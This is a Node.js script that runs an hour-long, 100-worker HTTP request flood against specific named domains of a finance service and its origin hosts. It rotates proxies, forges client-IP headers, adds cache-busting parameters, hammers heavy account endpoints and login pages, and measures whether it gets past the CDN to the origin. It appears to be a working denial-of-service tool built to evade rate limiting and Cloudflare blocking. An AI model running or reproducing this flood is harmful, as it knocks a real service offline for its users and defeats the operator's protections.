import fs from 'node:fs';
const API_ORIGIN = 'https://bitfi-api.onrender.com';
const WEB_ORIGIN = 'https://bitfi-web.onrender.com';
const WEB = 'https://bitfifinance.com';
const TOKEN = process.env.TARGET_ACCESS || '';
const MODE = (process.env.EGRESS_MODE || 'mixed').toLowerCase();
const args = process.argv.slice(2);
let SHARD = 0;
for (let i = 0; i < args.length; i++) if (args[i] === '--shard') SHARD = parseInt(args[++i] || '0', 10) || 0;
const DURATION_MS = Number(process.env.DURATION_MS || 3600000);
const CONC = Number(process.env.CONCURRENCY || 100);
const TIMEOUT_MS = Number(process.env.TIMEOUT_MS || 8000);
const RUN_ID = process.env.RUN_ID || 'bifi-manual';
const UA = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36';
const HEAVY = ['/me/balances', '/me/transactions?limit=50&offset=0', '/me/contracts', '/me/profile', '/me/network?period=all', '/me/deposits', '/me/withdrawals', '/me/rewards', '/me/sessions', '/me/security/mfa'];
let dispatchers = [];
if (MODE !== 'direct' && MODE !== 'vpn') {
  let list = (process.env.PROXY_LIST || '').split(/[,\s]+/).filter(Boolean);
  if (!list.length) { try { list = fs.readFileSync(new URL('../proxies.txt', import.meta.url), 'utf8').split(/[,\s]+/).filter(Boolean); } catch {} }
  list = list.map((p) => (p.startsWith('http') ? p : 'http://' + p));
  try {
    const { ProxyAgent } = await import('undici');
    dispatchers = list.map((p) => { try { return new ProxyAgent(p); } catch { return null; } }).filter(Boolean);
  } catch (e) { console.log('PROXYERR ' + (e && e.message)); }
}
function pickDispatcher() {
  if (MODE === 'direct' || MODE === 'vpn') return undefined;
  if (!dispatchers.length) return undefined;
  if (MODE === 'mixed' && Math.random() < 0.35) return undefined;
  return dispatchers[Math.floor(Math.random() * dispatchers.length)];
}
const rnd = () => Math.floor(Math.random() * 1e9).toString(36);
const pick = (a) => a[Math.floor(Math.random() * a.length)];
const randIp = () => `${1 + Math.floor(Math.random() * 223)}.${Math.floor(Math.random() * 256)}.${Math.floor(Math.random() * 256)}.${1 + Math.floor(Math.random() * 254)}`;
function baseHeaders() {
  const ip = randIp();
  return {
    'user-agent': UA, accept: 'text/html,application/xhtml+xml,application/json;q=0.9,*/*;q=0.8',
    'accept-language': 'en-US,en;q=0.9', 'cache-control': 'no-cache', pragma: 'no-cache',
    'x-forwarded-for': ip, 'cf-connecting-ip': ip, 'true-client-ip': ip, 'x-real-ip': ip,
    'sec-ch-ua': '"Google Chrome";v="131", "Chromium";v="131", "Not_A Brand";v="24"',
    'sec-ch-ua-mobile': '?0', 'sec-ch-ua-platform': '"Windows"',
  };
}
const st = { sent: 0, ok: 0, s301: 0, s401: 0, s403: 0, s404: 0, s429: 0, s5xx: 0, s4xx: 0, err: 0, to: 0, lat: [], byHost: {}, cf403: {}, apiOrigin200: 0 };
let stop = false;
const t0 = Date.now();
async function one() {
  const r = Math.random();
  let url, headers = baseHeaders(), host;
  if (r < 0.50) {
    host = 'bitfi-api.onrender.com';
    const p = pick(HEAVY);
    if (Math.random() < 0.5) url = API_ORIGIN + '/health?cb=' + rnd();
    else url = API_ORIGIN + p + (p.includes('?') ? '&' : '?') + 'cb=' + rnd();
    headers.accept = 'application/json, text/plain, */*';
    headers.origin = WEB; headers.referer = WEB + '/';
    if (TOKEN && Math.random() < 0.5) headers.authorization = 'Bearer ' + TOKEN;
  } else if (r < 0.80) {
    host = Math.random() < 0.5 ? 'bitfi-web.onrender.com' : 'bitfifinance.com';
    const base = host === 'bitfi-web.onrender.com' ? WEB_ORIGIN : WEB;
    url = base + '/?cb=' + rnd();
    headers.accept = 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8';
  } else {
    host = Math.random() < 0.5 ? 'bitfi-web.onrender.com' : 'bitfifinance.com';
    const base = host === 'bitfi-web.onrender.com' ? WEB_ORIGIN : WEB;
    const route = Math.random() < 0.5 ? '/login' : '/signup';
    url = base + route + '?cb=' + rnd();
    headers.accept = 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8';
  }
  const ac = new AbortController();
  const tm = setTimeout(() => ac.abort(), TIMEOUT_MS);
  const s0 = performance.now();
  try {
    const res = await fetch(url, { method: 'GET', headers, signal: ac.signal, dispatcher: pickDispatcher(), redirect: 'manual' });
    try { await res.arrayBuffer(); } catch {}
    const dt = Math.round(performance.now() - s0);
    const s = res.status;
    st.sent++; st.lat.push(dt); if (st.lat.length > 4000) st.lat.splice(0, 1000);
    const bh = st.byHost[host] || (st.byHost[host] = { n: 0, ok: 0, s403: 0, s429: 0, s5xx: 0, to: 0, err: 0 });
    bh.n++;
    if (s >= 200 && s < 300) { st.ok++; bh.ok++; if (host === 'bitfi-api.onrender.com' && /^https:\/\/bitfi-api\.onrender\.com\/health/.test(url)) st.apiOrigin200++; }
    else if (s === 301 || s === 302 || s === 307 || s === 308) st.s301++;
    else if (s === 401) st.s401++;
    else if (s === 403) { st.s403++; bh.s403++; st.cf403[host] = (st.cf403[host] || 0) + 1; }
    else if (s === 404) st.s404++;
    else if (s === 429) { st.s429++; bh.s429++; }
    else if (s >= 500) { st.s5xx++; bh.s5xx++; }
    else if (s >= 400) st.s4xx++;
  } catch (e) {
    st.sent++;
    const bh = st.byHost[host] || (st.byHost[host] = { n: 0, ok: 0, s403: 0, s429: 0, s5xx: 0, to: 0, err: 0 });
    bh.n++;
    if (e && (e.name === 'AbortError' || e.name === 'TimeoutError')) { st.to++; bh.to++; } else { st.err++; bh.err++; }
  } finally { clearTimeout(tm); }
}
async function worker() { while (!stop) { if (Date.now() - t0 >= DURATION_MS) { stop = true; break; } await one(); } }
function pct(arr, q) { if (!arr.length) return 0; const s = [...arr].sort((a, b) => a - b); return s[Math.min(s.length - 1, Math.floor(s.length * q))]; }
async function probeHosts() {
  const out = [];
  for (const [name, url] of [
    ['api-custom', 'https://api.bitfifinance.com/health?cb=' + rnd()],
    ['api-origin', API_ORIGIN + '/health?cb=' + rnd()],
    ['web-custom', WEB + '/?cb=' + rnd()],
    ['web-origin', WEB_ORIGIN + '/?cb=' + rnd()],
  ]) {
    const ac = new AbortController(); const tm = setTimeout(() => ac.abort(), 10000);
    const s0 = performance.now();
    try {
      const r = await fetch(url, { signal: ac.signal, dispatcher: pickDispatcher(), redirect: 'manual', headers: baseHeaders() });
      const body = (await r.text()).slice(0, 100).replace(/\s+/g, ' ');
      out.push({ name, status: r.status, ms: Math.round(performance.now() - s0), server: r.headers.get('server') || '', cf: r.headers.get('cf-mitigated') || '', body });
    } catch (e) { out.push({ name, status: 0, err: String(e.name || e) }); } finally { clearTimeout(tm); }
  }
  return out;
}
console.log(JSON.stringify({ t: new Date().toISOString(), phase: 'start', run_id: RUN_ID, agent: 'fengbo', shard: SHARD, mode: MODE, proxies: dispatchers.length, conc: CONC, duration_ms: DURATION_MS }));
const probes = await probeHosts();
console.log(JSON.stringify({ t: new Date().toISOString(), phase: 'hosttest', shard: SHARD, probes }));
const iv = setInterval(() => {
  const secs = Math.max(1, (Date.now() - t0) / 1000);
  console.log(JSON.stringify({ t: new Date().toISOString(), phase: 'progress', shard: SHARD, sec: Math.round(secs), sent: st.sent, rps: +(st.sent / secs).toFixed(1), ok: st.ok, s403: st.s403, s429: st.s429, s5xx: st.s5xx, to: st.to, p95: pct(st.lat, 0.95), byHost: st.byHost }));
}, 15000);
await Promise.all(Array.from({ length: CONC }, () => worker()));
clearInterval(iv);
const secs = Math.max(1, (Date.now() - t0) / 1000);
const result = {
  run_id: RUN_ID, agent: 'fengbo', shard: SHARD, mode: MODE, started_at: new Date(t0).toISOString(), ended_at: new Date().toISOString(),
  duration_sec: Math.round(secs), sent: st.sent, rps: +(st.sent / secs).toFixed(1), ok: st.ok, s301: st.s301, s401: st.s401, s403: st.s403,
  s404: st.s404, s429: st.s429, s5xx: st.s5xx, s4xx: st.s4xx, err: st.err, to: st.to, p50: pct(st.lat, 0.5), p95: pct(st.lat, 0.95),
  cf403: st.cf403, byHost: st.byHost, api_origin_health_200: st.apiOrigin200, direct_origin_bypass: (st.byHost['bitfi-api.onrender.com'] || {}).ok > 0, hosttest: probes,
};
fs.writeFileSync('result.json', JSON.stringify(result, null, 2));
console.log(JSON.stringify({ t: new Date().toISOString(), phase: 'final', ...result }));
for (const d of dispatchers) { try { await d.close(); } catch {} }
process.exit(0);
